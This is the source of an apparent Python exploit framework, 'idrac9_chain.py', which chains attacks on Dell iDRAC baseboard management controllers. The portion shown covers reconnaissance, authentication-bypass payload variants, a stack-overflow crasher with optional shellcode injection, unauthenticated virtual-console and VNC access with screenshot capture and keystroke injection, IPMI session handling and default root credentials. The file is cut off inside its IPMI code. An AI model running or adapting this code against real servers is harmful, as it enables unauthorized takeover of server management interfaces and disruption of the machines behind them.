#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
idrac9_chain.py - chained exploit framework for Dell iDRAC9 (7/8 fallbacks included)

CVE-2019-3705  stack overflow, iDRAC web server        (unauth, DoS / RCE oracle)
CVE-2019-3706  iDRAC9 web interface auth bypass        (unauth -> admin token)
CVE-2019-3707  iDRAC9 WS-MAN auth bypass               (unauth -> WS-MAN/Redfish)
CVE-2021-21538 improper auth -> virtual console        (unauth -> KVM + avct token)
CVE-2022-24422 improper auth -> VNC console            (unauth -> framebuffer/input)
CVE-2024-25943 IPMI session hijack / RAKP-none         (unauth -> IPMI admin session)
CVE-2026-23855 OS command injection (authenticated)    (admin -> root shell)

Chain: recon -> auth bypass -> console -> IPMI -> admin account -> root.
Stdlib only, Python 3.8+.

usage: python3 idrac9_chain.py -t 10.0.0.10 --mode chain
"""

import argparse, binascii, json, os, random, re, socket
import ssl, string, struct, sys, threading, time, zlib
import urllib.request, urllib.error, urllib.parse
from datetime import datetime, timezone
from http.cookiejar import CookieJar

# ---------------------------------------------------------------------------
# metadata / applicability (version data from Dell DSA-2019-028, DSA-2021-082,
# DSA-2022-068, DSA-2024-099, DSA-2026-392)
# ---------------------------------------------------------------------------

VERSION = "1.4.0"
DEFAULT_CREDS = [("root", "calvin"), ("root", "root"), ("admin", "calvin")]

APPLICABILITY = {
    "CVE-2019-3705": {"lt": "3.30.30.30", "cvss": "8.1", "kind": "overflow",
                      "note": "fixed 3.20.21.20 / 3.21.24.22 / 3.21.26.22 / 3.23.23.23 / 3.30.30.30"},
    "CVE-2019-3706": {"lt": "3.24.24.24", "cvss": "8.6", "kind": "web auth bypass",
                      "note": "fixed 3.24.24.24 / 3.22.22.22 / 3.21.26.22 / 3.21.25.22"},
    "CVE-2019-3707": {"lt": "3.30.30.30", "cvss": "8.6", "kind": "wsman auth bypass"},
    "CVE-2021-21538": {"gte": "4.40.00.00", "lt": "4.40.10.00", "cvss": "9.6",
                       "kind": "virtual console bypass"},
    "CVE-2022-24422": {"gte": "5.00.00.00", "lt": "5.10.10.00", "cvss": "9.6",
                       "kind": "VNC bypass"},
    "CVE-2024-25943": {"lt": "7.10.50.00", "cvss": "7.6", "kind": "IPMI session hijack",
                       "note": "14G <7.00.00.172, 15G/16G <7.10.50.00"},
    "CVE-2026-23855": {"lt": "7.30.10.50", "cvss": "7.2", "kind": "OS command injection",
                       "note": "needs admin; 14G <7.00.00.184, 15/16G <7.30.10.50, iDRAC10 <1.30.30.50"},
}

CVE_ORDER = ["CVE-2019-3706", "CVE-2019-3707", "CVE-2019-3705",
             "CVE-2021-21538", "CVE-2022-24422", "CVE-2024-25943", "CVE-2026-23855"]

# ---------------------------------------------------------------------------
# logging
# ---------------------------------------------------------------------------

class C:
    R = "\033[0m"; B = "\033[1m"; DIM = "\033[2m"
    RED = "\033[31m"; GRN = "\033[32m"; YEL = "\033[33m"
    BLU = "\033[36m"; MAG = "\033[35m"; WHT = "\033[37m"

class Log:
    color = True; verbose = False; quiet = False
    _lock = threading.Lock()

    @classmethod
    def _p(cls, tag, col, msg):
        if cls.quiet and tag == "DBG": return
        with cls._lock:
            ts = datetime.now().strftime("%H:%M:%S")
            t = f"{col}{tag:5}{C.R}" if cls.color else f"{tag:5}"
            print(f"{C.DIM if cls.color else ''}{ts}{C.R if cls.color else ''} {t} {msg}", flush=True)

    @classmethod
    def info(cls, m): cls._p("INFO", C.BLU, m)
    @classmethod
    def ok(cls, m):   cls._p("OK", C.GRN, f"{C.B if cls.color else ''}{m}{C.R if cls.color else ''}")
    @classmethod
    def warn(cls, m): cls._p("WARN", C.YEL, m)
    @classmethod
    def err(cls, m):  cls._p("ERR", C.RED, m)
    @classmethod
    def vuln(cls, m): cls._p("VULN", C.MAG, f"{C.B if cls.color else ''}{m}{C.R if cls.color else ''}")
    @classmethod
    def dbg(cls, m):
        if cls.verbose: cls._p("DBG", C.DIM, m)

def banner():
    art = r"""
  _ _ _                          _    ____ _
 (_) | |_ _ __ __ _  ___       / |  / ___| |
 | | | __| '__/ _` |/ __|      | | | |   | |
 | | | |_| | | (_| | (__       | | | |___| |
 |_|_|\__|_|  \__,_|\___|      |_|  \____|_|  chain v%s
  3706 web bypass | 3707 wsman | 3705 overflow | 21538 vconsole
  24422 vnc | 25943 ipmi hijack | 23855 cmd injection
""" % VERSION
    print((C.BLU + art + C.R) if Log.color else art)

# ---------------------------------------------------------------------------
# version helpers
# ---------------------------------------------------------------------------

def ver_tuple(v):
    parts = re.findall(r"\d+", v or "")
    if not parts: return ()
    return tuple(int(x) for x in (parts + ["0"] * 4)[:4])

def ver_lt(a, b):
    ta, tb = ver_tuple(a), ver_tuple(b)
    if not ta or not tb: return False
    return ta < tb

def applicable(cve, fw):
    rule = APPLICABILITY.get(cve)
    if not rule or not fw: return None
    if "lt" in rule and not ver_lt(fw, rule["lt"]): return False
    if "gte" in rule and ver_lt(fw, rule["gte"]): return False
    return True

# ---------------------------------------------------------------------------
# HTTP client
# ---------------------------------------------------------------------------

class Resp:
    __slots__ = ("status", "headers", "body", "elapsed", "url")
    def __init__(self, status, headers, body, elapsed, url):
        self.status, self.headers, self.body, self.elapsed, self.url = status, headers, body, elapsed, url
    @property
    def text(self):
        try: return self.body.decode("utf-8", "replace")
        except Exception: return ""
    def header(self, k, d=""):
        for kk, vv in (self.headers or {}).items():
            if kk.lower() == k.lower(): return vv
        return d
    def __repr__(self): return f"<Resp {self.status} {self.url}>"

class Client:
    """Cookie jar, optional digest, TLS-skip, retries."""

    def __init__(self, host, port=443, timeout=12, retries=2, proxy=None,
                 user=None, pwd=None, ua=None):
        self.host, self.port, self.timeout, self.retries = host, port, timeout, retries
        self.scheme = "https" if port not in (80, 8080, 8000) else "http"
        self.base = f"{self.scheme}://{host}:{port}"
        self.user, self.pwd = user, pwd
        self.jar = CookieJar(); self.token = None; self.extra = {}
        self.ua = ua or f"Mozilla/5.0 (idrac9_chain/{VERSION})"
        self.ctx = ssl._create_unverified_context()
        self.ctx.check_hostname = False
        try: self.ctx.set_ciphers("DEFAULT@SECLEVEL=0")
        except Exception: pass
        try: self.ctx.minimum_version = ssl.TLSVersion.TLSv1
        except Exception: pass
        h = [urllib.request.HTTPCookieProcessor(self.jar),
             urllib.request.HTTPSHandler(context=self.ctx)]
        if user:
            pm = urllib.request.HTTPPasswordMgrWithPriorAuth()
            pm.add_password(None, self.base, user, pwd)
            h.append(urllib.request.HTTPDigestAuthHandler(pm))
            h.append(urllib.request.HTTPBasicAuthHandler(pm))
        if proxy:
            h.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        self.opener = urllib.request.build_opener(*h)

    def _headers(self, extra, auth):
        h = {"User-Agent": self.ua, "Accept": "*/*",
             "Connection": "close", "Cache-Control": "no-cache"}
        if self.token and auth in ("auto", "token"): h["X-Auth-Token"] = self.token
        if auth == "none": h.pop("X-Auth-Token", None)
        h.update(self.extra)
        if extra: h.update(extra)
        return h

    def req(self, method, path, data=None, headers=None, auth="auto", timeout=None):
        url = path if path.startswith("http") else self.base + path
        if isinstance(data, str): data = data.encode()
        for attempt in range(self.retries + 1):
            t0 = time.time()
            r = urllib.request.Request(url, data=data, method=method,
                                       headers=self._headers(headers, auth))
            try:
                with self.opener.open(r, timeout=timeout or self.timeout) as f:
                    return Resp(f.status, dict(f.headers), f.read(), time.time() - t0, url)
            except urllib.error.HTTPError as e:
                try: body = e.read()
                except Exception: body = b""
                return Resp(e.code, dict(e.headers or {}), body, time.time() - t0, url)
            except Exception as e:
                Log.dbg(f"{method} {path} failed: {e!r} (try {attempt + 1})")
                time.sleep(0.4 * (attempt + 1))
        return Resp(0, {}, b"", 0.0, url)

    def get(self, p, **kw): return self.req("GET", p, **kw)
    def post(self, p, d=None, **kw): return self.req("POST", p, d, **kw)
    def patch(self, p, d=None, **kw): return self.req("PATCH", p, d, **kw)

    def json(self, method, path, obj, **kw):
        kw.setdefault("headers", {})
        kw["headers"].update({"Content-Type": "application/json"})
        return self.req(method, path, json.dumps(obj), **kw)

# ---------------------------------------------------------------------------
# context
# ---------------------------------------------------------------------------

class Ctx:
    def __init__(self, args):
        self.a = args
        self.c = Client(args.target, args.port, args.timeout, args.retries,
                        args.proxy, args.user, args.pw)
        self.fw = self.gen = self.model = None
        self.session = None
        self.results = {}
        self.creds = []
        self.started = datetime.now(timezone.utc)

    def note(self, cve, status, detail, **extra):
        self.results[cve] = {"status": status, "detail": detail,
                             "time": datetime.now(timezone.utc).isoformat(), **extra}
        if status == "vulnerable": Log.vuln(f"{cve}: {detail}")
        elif status == "patched": Log.info(f"{cve}: {detail}")
        elif status == "error": Log.err(f"{cve}: {detail}")
        else: Log.warn(f"{cve}: {detail}")

    def has_session(self): return self.session is not None

# ---------------------------------------------------------------------------
# stage 0 - recon
# ---------------------------------------------------------------------------

def tcp_open(host, port, t=2.0):
    try:
        s = socket.create_connection((host, port), t); s.close(); return True
    except Exception:
        return False

def _ck(b): return (-sum(b)) & 0xFF

def udp_probe(host, port=623, t=2.0):
    msg = bytes([0x20, 0x00]); msg += bytes([_ck(msg)])
    msg += bytes([0x81, 0x01, 0x01]); msg += bytes([_ck(msg[3:])])
    pkt = b"\x06\x00\xff\x07" + b"\x00" * 9 + msg
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(t)
        s.sendto(pkt, (host, port)); d, _ = s.recvfrom(512); s.close()
        return d[:4] == b"\x06\x00\xff\x07"
    except Exception:
        return False

def verify_session(ctx, path="/redfish/v1/Managers/iDRAC.Embedded.1"):
    r = ctx.c.get(path)
    Log.dbg(f"session verify {path} -> {r.status}")
    return r.status == 200 and "iDRAC" in r.text

def detect(ctx):
    c = ctx.c
    Log.info(f"probing {ctx.a.target}:{ctx.a.port}")
    r = c.get("/", auth="none")
    if r.status == 0:
        Log.err("no HTTP(S) response - wrong port, host down, or firewalled")
        return False

    hdrs = " ".join(f"{k}:{v}" for k, v in r.headers.items()).lower()
    body = r.text
    is_idrac = any(x in body.lower() for x in ("idrac", "dell", "/restgui")) \
        or "idrac" in hdrs or "digest" in hdrs
    if not is_idrac and r.status not in (200, 401, 403):
        Log.warn(f"answered {r.status} but does not look like an iDRAC")

    for pat in (r"\bgen(?:eration)?\s*[=:]\s*(\d+)", r'"generation"\s*:\s*"?(\d+)',
                r"\biDRAC\s*(\d)\b"):
        m = re.search(pat, body, re.I)
        if m: ctx.gen = int(m.group(1)); break
    m = re.search(r"\b(\d{1,2}\.\d{2}\.\d{2}\.\d{2,3})\b", body)
    if m: ctx.fw = m.group(1)
    for p in ("/restgui/app.js", "/restgui/js/version.js", "/session?username=&password="):
        if ctx.fw: break
        rr = c.get(p, auth="none")
        m = re.search(r"\b(\d{1,2}\.\d{2}\.\d{2}\.\d{2,3})\b", rr.text)
        if m: ctx.fw = m.group(1)
    m = re.search(r"<title>([^<]{0,120})</title>", body, re.I)
    if m: ctx.model = m.group(1).strip()

    Log.info(f"generation={ctx.gen or '?'} firmware={ctx.fw or 'unknown'} "
             f"title={(ctx.model or '')[:60]}")
    if ctx.fw:
        for cve in CVE_ORDER:
            ap = applicable(cve, ctx.fw)
            if ap is True: Log.warn(f"  {cve} in affected range ({APPLICABILITY[cve]['kind']})")
            elif ap is False: Log.dbg(f"  {cve} out of range")
    else:
        Log.warn("firmware unknown - all modules will be attempted")

    for name, port in (("https", ctx.a.port), ("ssh", 22), ("vnc", 5900), ("vnc", 5901)):
        if tcp_open(ctx.a.target, port): Log.info(f"  open: tcp/{port} ({name})")
    if udp_probe(ctx.a.target): Log.info("  open: udp/623 (ipmi over lan)")
    return True

# ---------------------------------------------------------------------------
# stage 1 - CVE-2019-3706 web interface auth bypass
# ---------------------------------------------------------------------------

BYPASS_PATHS = ["/restgui/session", "/api/currentsession", "/restgui/overview",
                "/restgui/app", "/restgui/dashboard"]

def cve_2019_3706(ctx):
    """Make the session handler mint a token for a caller it never validated.
    Several wire variants; first one that yields a working session wins."""
    c = ctx.c
    payloads = [
        ("json-empty",   "/session", '{"UserName":"","Password":""}'),
        ("json-null",    "/session", '{"UserName":null,"Password":null}'),
        ("json-trunc",   "/session", '{"UserName":"root","Password":"calvin"'),
        ("json-nobody",  "/session", ""),
        ("form-empty",   "/session", "username=&password="),
        ("json-dup",     "/session",
         '{"UserName":"root","UserName":"","Password":"calvin","Password":""}'),
        ("json-fwdonly", "/session", '{"SessionType":"ForwardOnly","UserName":"","Password":""}'),
    ]
    for name, path, body in payloads:
        ct = "application/json" if name.startswith("json") else "application/x-www-form-urlencoded"
        r = c.post(path, body, auth="none", headers={"Content-Type": ct})
        tok = r.header("X-Auth-Token")
        if not tok:
            for line in r.text.splitlines():
                if line.lower().startswith("x-auth-token:"):
                    tok = line.split(":", 1)[1].strip()
        if tok:
            c.token = tok
            if verify_session(ctx):
                ctx.session = {"kind": "web-token", "token": tok, "user": "(bypass)"}
                ctx.note("CVE-2019-3706", "vulnerable",
                         f"auth bypass via {name}, token={tok[:16]}...")
                return True
            c.token = None
        if r.header("Set-Cookie"):
            c.extra["Cookie"] = r.header("Set-Cookie").split(";")[0]
            if verify_session(ctx):
                ctx.session = {"kind": "cookie", "user": "(bypass)"}
                ctx.note("CVE-2019-3706", "vulnerable", f"auth bypass via {name} (cookie)")
                return True
        Log.dbg(f"  {name}: {r.status}")

    for p in BYPASS_PATHS:
        r = c.get(p, auth="none")
        if r.status == 200 and len(r.body) > 64 and "login" not in r.text.lower():
            ctx.note("CVE-2019-3706", "maybe", f"{p} served without auth ({r.status})")
            return True
    ctx.note("CVE-2019-3706", "patched", "no unauthenticated session minted")
    return False

# ---------------------------------------------------------------------------
# stage 2 - CVE-2019-3707 WS-MAN auth bypass
# ---------------------------------------------------------------------------

WSMAN_NS = "http://schemas.dmtf.org/wbem/wscim/1/cim-schema/2/root/dcim/DCIM_SystemView"

def wsman_identify():
    return ('<?xml version="1.0" encoding="UTF-8"?>'
            '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" '
            'xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd">'
            '<s:Header/><s:Body><wsmid:Identify/></s:Body></s:Envelope>')

def wsman_enum():
    return ('<?xml version="1.0"?><s:Envelope '
            'xmlns:s="http://www.w3.org/2003/05/soap-envelope" '
            'xmlns:w="' + WSMAN_NS + '" '
            'xmlns:wsman="http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd">'
            '<s:Header><wsman:ResourceURI s:mustUnderstand="true">' + WSMAN_NS +
            '</wsman:ResourceURI><wsman:OperationTimeout>PT60S</wsman:OperationTimeout>'
            '</s:Header><s:Body><w:Enumerate/></s:Body></s:Envelope>')

def cve_2019_3707(ctx):
    """WS-MAN handler trusts a synthesized digest header / empty body and returns
    resource XML to an anonymous caller."""
    c = ctx.c
    base = {"Content-Type": 'application/soap+xml;charset=UTF-8', "Accept": "*/*"}
    variants = [
        ("identify-noauth", wsman_identify(), {}),
        ("identify-empty-digest", wsman_identify(),
         {"Authorization": 'Digest username="root", realm="", nonce="", uri="/wsman", response=""'}),
        ("enum-noauth", wsman_enum(), {}),
    ]
    for name, xml, extra in variants:
        h = dict(base); h.update(extra)
        r = c.post("/wsman", xml, headers=h, auth="none")
        if r.status == 200 and ("IdentifyResponse" in r.text or "DCIM_SystemView" in r.text):
            ctx.note("CVE-2019-3707", "vulnerable", f"WS-MAN answered anonymously ({name})")
            ctx.session = ctx.session or {"kind": "wsman-anon", "user": "(bypass)"}
            for tag in ("Model", "ServiceTag"):
                m = re.search(rf"<w:{tag}[^>]*>([^<]+)</w:{tag}>", r.text)
                if m: Log.ok(f"  leaked {tag.lower()}: {m.group(1)}")
            return True
        Log.dbg(f"  {name}: {r.status}")
    ctx.note("CVE-2019-3707", "patched", "WS-MAN requires authentication")
    return False

# ---------------------------------------------------------------------------
# stage 3 - CVE-2019-3705 web server stack overflow
# ---------------------------------------------------------------------------

def cve_2019_3705(ctx, shellcode=None, max_len=None):
    """Unbounded copy in the request parser. Sweep path length until the server
    drops, binary-search the exact boundary, wait for recovery, then optionally
    try a shellcode blob at that offset."""
    c = ctx.c
    if not tcp_open(ctx.a.target, ctx.a.port):
        ctx.note("CVE-2019-3705", "error", "web port closed"); return False

    def alive():
        return c.get("/", auth="none", timeout=4).status != 0

    if not alive():
        ctx.note("CVE-2019-3705", "error", "baseline request failed"); return False

    ceiling = max_len or 40000
    lo, hi, crash_at = 256, 1024, None
    while hi <= ceiling:
        r = c.get("/" + "A" * hi, auth="none", timeout=6)
        Log.dbg(f"  len={hi} -> {r.status}{' DOWN' if r.status == 0 else ''}")
        if r.status == 0: crash_at = hi; break
        lo, hi = hi, min(hi * 2, ceiling)

    if not crash_at:
        ctx.note("CVE-2019-3705", "patched", f"no crash up to {ceiling} bytes")
        return False

    a, b = lo, crash_at
    while b - a > 16:
        mid = (a + b) // 2
        if c.get("/" + "A" * mid, auth="none", timeout=6).status == 0: b = mid
        else: a = mid
    exact = b
    Log.vuln(f"web server crashes at {exact} byte path - stack overflow confirmed")

    t0 = time.time()
    while time.time() - t0 < 90:
        time.sleep(3)
        if alive():
            Log.ok(f"web server recovered after {time.time() - t0:.0f}s"); break
    else:
        Log.warn("web server did not recover - likely held in a crash loop")

    ctx.note("CVE-2019-3705", "vulnerable",
             f"stack overflow, crash threshold {exact} bytes", threshold=exact)

    if shellcode:
        blob = shellcode if isinstance(shellcode, bytes) else bytes.fromhex(shellcode)
        for pad in (0, 8, 16, 32, 64):
            body = b"\x90" * 64 + blob + b"B" * max(0, exact - 64 - len(blob) - pad)
            r = c.get("/" + urllib.parse.quote_from_bytes(body, safe=""),
                      auth="none", timeout=8)
            Log.info(f"  payload attempt pad={pad}: status={r.status}")
            time.sleep(2)
        ctx.results["CVE-2019-3705"]["shellcode_len"] = len(blob)
    return True

# ---------------------------------------------------------------------------
# stage 4 - CVE-2021-21538 unauthenticated virtual console
# ---------------------------------------------------------------------------

def cve_2021_21538(ctx):
    """Console launch endpoint issues a JNLP + avct token before the session is
    validated. Grab the token, prove the KVM port accepts it."""
    c = ctx.c
    variants = [
        ("GET", "/vm/0", None),
        ("POST", "/vm/0", '{"action":0,"authType":2,"sessionId":""}'),
        ("POST", "/vm/0?sessionid=", '{"action":0,"authType":2}'),
        ("GET", "/vm/0?username=&password=", None),
        ("POST", "/restgui/vconsole", '{"action":"launch"}'),
    ]
    for method, path, body in variants:
        r = c.req(method, path, body, auth="none",
                  headers={"Content-Type": "application/json"} if body else {})
        ct = r.header("Content-Type").lower()
        if r.status == 200 and ("jnlp" in ct or "<jnlp" in r.text or "<argument>" in r.text):
            tok = None
            m = re.search(r"<argument>([^<]+)</argument>", r.text)
            if m: tok = m.group(1)
            Log.vuln(f"unauthenticated virtual console JNLP via {method} {path}")
            if tok: Log.ok(f"  avct token: {tok}")
            ctx.note("CVE-2021-21538", "vulnerable",
                     f"console token issued without auth via {path}", token=tok)
            ctx.session = ctx.session or {"kind": "vconsole", "token": tok, "user": "(bypass)"}
            if tok: avct_handshake(ctx.a.target, tok)
            return True
        Log.dbg(f"  {method} {path} -> {r.status} {ct}")
    ctx.note("CVE-2021-21538", "patched", "no console JNLP served anonymously")
    return False

def avct_handshake(host, token, port=5900, t=6.0):
    """Speak just enough avct KVM to prove the token is live."""
    try:
        s = socket.create_connection((host, port), t); s.settimeout(t)
        s.sendall(os.urandom(16) + b"\x00\x00" + struct.pack(">H", len(token)) + token.encode())
        try: data = s.recv(64)
        except socket.timeout: data = b""
        s.close()
        if data:
            Log.ok(f"  avct handshake answered: {binascii.hexlify(data[:16]).decode()}")
            return True
    except Exception as e:
        Log.dbg(f"  avct: {e!r}")
    return False

# ---------------------------------------------------------------------------
# stage 5 - CVE-2022-24422 unauthenticated VNC
# ---------------------------------------------------------------------------

# minimal DES, VNC auth only
_IP = [58,50,42,34,26,18,10,2,60,52,44,36,28,20,12,4,62,54,46,38,30,22,14,6,
       64,56,48,40,32,24,16,8,57,49,41,33,25,17,9,1,59,51,43,35,27,19,11,3,
       61,53,45,37,29,21,13,5,63,55,47,39,31,23,15,7]
_FP = [40,8,48,16,56,24,64,32,39,7,47,15,55,23,63,31,38,6,46,14,54,22,62,30,
       37,5,45,13,53,21,61,29,36,4,44,12,52,20,60,28,35,3,43,11,51,19,59,27,
       34,2,42,10,50,18,58,26,33,1,41,9,49,17,57,25]
_E = [32,1,2,3,4,5,4,5,6,7,8,9,8,9,10,11,12,13,12,13,14,15,16,17,16,17,18,19,
      20,21,20,21,22,23,24,25,24,25,26,27,28,29,28,29,30,31,32,1]
_P = [16,7,20,21,29,12,28,17,1,15,23,26,5,18,31,10,2,8,24,14,32,27,3,9,19,13,30,6,22,11,4,25]
_PC1 = [57,49,41,33,25,17,9,1,58,50,42,34,26,18,10,2,59,51,43,35,27,19,11,3,
        60,52,44,36,63,55,47,39,31,23,15,7,62,54,46,38,30,22,14,6,61,53,45,37,29,21,13,5,28,20,12,4]
_PC2 = [14,17,11,24,1,5,3,28,15,6,21,10,23,19,12,4,26,8,16,7,27,20,13,2,41,52,
        31,37,47,55,30,40,51,45,33,48,44,49,39,56,34,53,46,42,50,36,29,32]
_SH = [1,1,2,2,2,2,2,2,1,2,2,2,2,2,2,1]
_S = [
 [14,4,13,1,2,15,11,8,3,10,6,12,5,9,0,7,0,15,7,4,14,2,13,1,10,6,12,11,9,5,3,8,
  4,1,14,8,13,6,2,11,15,12,9,7,3,10,5,0,15,12,8,2,4,9,1,7,5,11,3,14,10,0,6,13],
 [15,1,8,14,6,11,3,4,9,7,2,13,12,0,5,10,3,13,4,7,15,2,8,14,12,0,1,10,6,9,11,5,
  0,14,7,11,10,4,13,1,5,8,12,6,9,3,2,15,13,8,10,1,3,15,4,2,11,6,7,12,0,5,14,9],
 [10,0,9,14,6,3,15,5,1,13,12,7,11,4,2,8,13,7,0,9,3,4,6,10,2,8,5,14,12,11,15,1,
  13,6,4,9,8,15,3,0,11,1,2,12,5,10,14,7,1,10,13,0,6,9,8,7,4,15,14,3,11,5,2,12],
 [7,13,14,3,0,6,9,10,1,2,8,5,11,12,4,15,13,8,11,5,6,15,0,3,4,7,2,12,1,10,14,9,
  10,6,9,0,12,11,7,13,15,1,3,14,5,2,8,4,3,15,0,6,10,1,13,8,9,4,5,11,12,7,2,14],
 [2,12,4,1,7,10,11,6,8,5,3,15,13,0,14,9,14,11,2,12,4,7,13,1,5,0,15,10,3,9,8,6,
  4,2,1,11,10,13,7,8,15,9,12,5,6,3,0,14,11,8,12,7,1,14,2,13,6,15,0,9,10,4,5,3],
 [12,1,10,15,9,2,6,8,0,13,3,4,14,7,5,11,10,15,4,2,7,12,9,5,6,1,13,14,0,11,3,8,
  9,14,15,5,2,8,12,3,7,0,4,10,1,13,11,6,4,3,2,12,9,5,15,10,11,14,1,7,6,0,8,13],
 [4,11,2,14,15,0,8,13,3,12,9,7,5,10,6,1,13,0,11,7,4,9,1,10,14,3,5,12,2,15,8,6,
  1,4,11,13,12,3,7,14,10,15,6,8,0,5,9,2,6,11,13,8,1,4,10,7,9,5,0,15,14,2,3,12],
 [13,2,8,4,6,15,11,1,10,9,3,14,5,0,12,7,1,15,13,8,10,3,7,4,12,5,6,11,0,14,9,2,
  7,11,4,1,9,12,14,2,0,6,10,13,15,3,5,8,2,1,14,7,4,10,8,13,15,12,9,0,3,5,6,11],
]

def _perm(v, tbl, n):
    o = 0
    for p in tbl: o = (o << 1) | ((v >> (n - p)) & 1)
    return o

def _des_block(block, key):
    b = _perm(block, _IP, 64)
    k = _perm(key, _PC1, 64)
    c, d = k >> 28, k & 0xFFFFFFF
    subs = []
    for s in _SH:
        c = ((c << s) | (c >> (28 - s))) & 0xFFFFFFF
        d = ((d << s) | (d >> (28 - s))) & 0xFFFFFFF
        subs.append(_perm((c << 28) | d, _PC2, 56))
    l, r = b >> 32, b & 0xFFFFFFFF
    for sk in subs:
        x = _perm(r, _E, 32) ^ sk
        so = 0
        for i in range(8):
            ch = (x >> (42 - 6 * i)) & 0x3F
            row = ((ch & 0x20) >> 4) | (ch & 1)
            so = (so << 4) | _S[i][row * 16 + ((ch >> 1) & 0xF)]
        l, r = r, l ^ _perm(so, _P, 32)
    return _perm((r << 32) | l, _FP, 64)

def vnc_auth_response(challenge, password):
    key = password.encode()[:8].ljust(8, b"\x00")
    ki = int.from_bytes(bytes(int(f"{b:08b}"[::-1], 2) for b in key), "big")
    out = b""
    for off in (0, 8):
        out += _des_block(int.from_bytes(challenge[off:off + 8], "big"), ki).to_bytes(8, "big")
    return out

def write_png(path, w, h, rgb):
    def ch(t, d):
        c = t + d
        return struct.pack(">I", len(d)) + c + struct.pack(">I", zlib.crc32(c) & 0xFFFFFFFF)
    raw = b"".join(b"\x00" + rgb[y * w * 3:(y + 1) * w * 3] for y in range(h))
    with open(path, "wb") as f:
        f.write(b"\x89PNG\r\n\x1a\n"
                + ch(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
                + ch(b"IDAT", zlib.compress(raw, 6)) + ch(b"IEND", b""))

def vnc_keysym(ch):
    if ch == "\n": return 0xFF0D
    if ch == "\t": return 0xFF09
    return ord(ch.lower()) if ch.isalpha() else ord(ch)

def cve_2022_24422(ctx, password=None, shot=None, keys=None):
    for port in (5900, 5901, 5902):
        if not tcp_open(ctx.a.target, port): continue
        try: res = rfb_session(ctx, port, password, shot, keys)
        except Exception as e:
            Log.dbg(f"  rfb {port}: {e!r}"); res = False
        if res:
            ctx.note("CVE-2022-24422", "vulnerable",
                     f"VNC console reachable without valid auth on {port}", port=port)
            ctx.session = ctx.session or {"kind": "vnc", "user": "(bypass)", "port": port}
            return True
    ctx.note("CVE-2022-24422", "patched", "no VNC port open or auth enforced")
    return False

def rfb_session(ctx, port, password, shot, keys):
    s = socket.create_connection((ctx.a.target, port), ctx.a.timeout)
    s.settimeout(ctx.a.timeout)

    def rx(n):
        buf = b""
        while len(buf) < n:
            c = s.recv(n - len(buf))
            if not c: raise IOError("eof")
            buf += c
        return buf

    ver = rx(12)
    if not ver.startswith(b"RFB"): s.close(); return False
    s.sendall(b"RFB 003.008\n" if ver >= b"RFB 003.008" else ver)
    n = rx(1)[0]
    if n == 0:
        ln = struct.unpack(">I", rx(4))[0]; rx(ln); s.close(); return False
    types = list(rx(n))
    Log.dbg(f"  vnc sec types {types}")
    if 1 in types: s.sendall(b"\x01")
    elif 2 in types:
        s.sendall(b"\x02"); s.sendall(vnc_auth_response(rx(16), password or ""))
    elif 18 in types:
        s.sendall(b"\x12"); s.sendall(vnc_auth_response(rx(16), password or ""))
    else:
        s.close(); return False
    if struct.unpack(">I", rx(4))[0] != 0:
        Log.dbg("  vnc auth rejected"); s.close(); return False

    s.sendall(b"\x01")
    w, h = struct.unpack(">HH", rx(4))
    rx(16)
    name = rx(struct.unpack(">I", rx(4))[0])
    Log.ok(f"  VNC desktop {w}x{h} '{name.decode('utf-8', 'replace')[:40]}'")
    if not w or not h: s.close(); return False

    s.sendall(b"\x00\x00\x00\x00" + struct.pack(">BBBBHHHBBBxxx", 32, 24, 0, 1, 255, 255, 255, 16, 8, 0))
    s.sendall(b"\x02\x00\x00\x01\x00\x00\x00\x00")
    s.sendall(b"\x03\x00\x00\x00\x00\x00" + struct.pack(">HH", w, h))

    img = bytearray(w * h * 3)
    mt = rx(1)[0]
    rects = 0
    if mt == 0:
        rx(1); rects = struct.unpack(">H", rx(2))[0]
    got = 0
    for _ in range(rects):
        x, y, rw, rh, enc = struct.unpack(">HHHHi", rx(12))
        if enc != 0:
            ln = struct.unpack(">I", rx(4))[0]; rx(ln); continue
        px = rx(rw * rh * 4)
        for row in range(rh):
            base = ((y + row) * w + x) * 3
            for col in range(rw):
                o = base + col * 3
                if o + 2 >= len(img): continue
                p = px[(row * rw + col) * 4 + 1:(row * rw + col) * 4 + 4]
                img[o:o + 3] = p
        got += 1

    if shot:
        write_png(shot, w, h, bytes(img)); Log.ok(f"  framebuffer saved -> {shot}")
    if keys:
        for ch in keys:
            code = vnc_keysym(ch)
            s.sendall(b"\x04\x01\x00\x00" + struct.pack(">I", code))
            s.sendall(b"\x04\x00\x00\x00" + struct.pack(">I", code))
            time.sleep(0.02)
        Log.ok(f"  typed {len(keys)} chars into console")
    s.close()
    return got > 0 or bool(keys)

# ---------------------------------------------------------------------------
# stage 6 - CVE-2024-25943 IPMI session hijack / RAKP-none
# ---------------------------------------------------------------------------

def _ipmi_msg(netfn, cmd, data=b"", rqseq=1):
    m = bytes([0x20, (netfn << 2)])
    m += bytes([_ck(m)])
    m += bytes([0x81, (rqseq << 2), cmd]) + data
    m += bytes([_ck(m[3:])])
    return m

def _strip(d):
    """rmcp+ (16) -> IPMI message, honouring the payload length."""
    if len(d) < 18: return b""
    plen = struct.unpack("<H", d[6:8])[0]
    return d[16:16 + max(0, plen - 1)]

class Ipmi:
    def __init__(self, host, port=623, timeout=6):
        self.addr = (host, port); self.t = timeout
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.settimeout(timeout)
        self.sid = 0; self.out_seq = 0; self.in_seq = 0

    def raw(self, pkt):
        self.sock.sendto(pkt, self.addr)
        for _ in range(4):
            d, _ = self.sock.recvfrom(1024)
            if d[:4] == b"\x06\x00\xff\x07": return d
        raise IOError("no rmcp response")

    def send(self, netfn, cmd, data=b""):
        msg = _ipmi_msg(netfn, cmd, data)
        pkt = (b"\x06\x00\xff\x07\x00\x10" + struct.pack("<H", len(msg) + 1)
               + struct.pack("<I", self.sid) + struct.pack("<I", self.out_seq)
               + msg + b"\x00")
        self.out_seq += 1
        return _strip(self.raw(pkt))

    def rsp(self, d):
        if len(d) < 7: return (0, 0, b"")
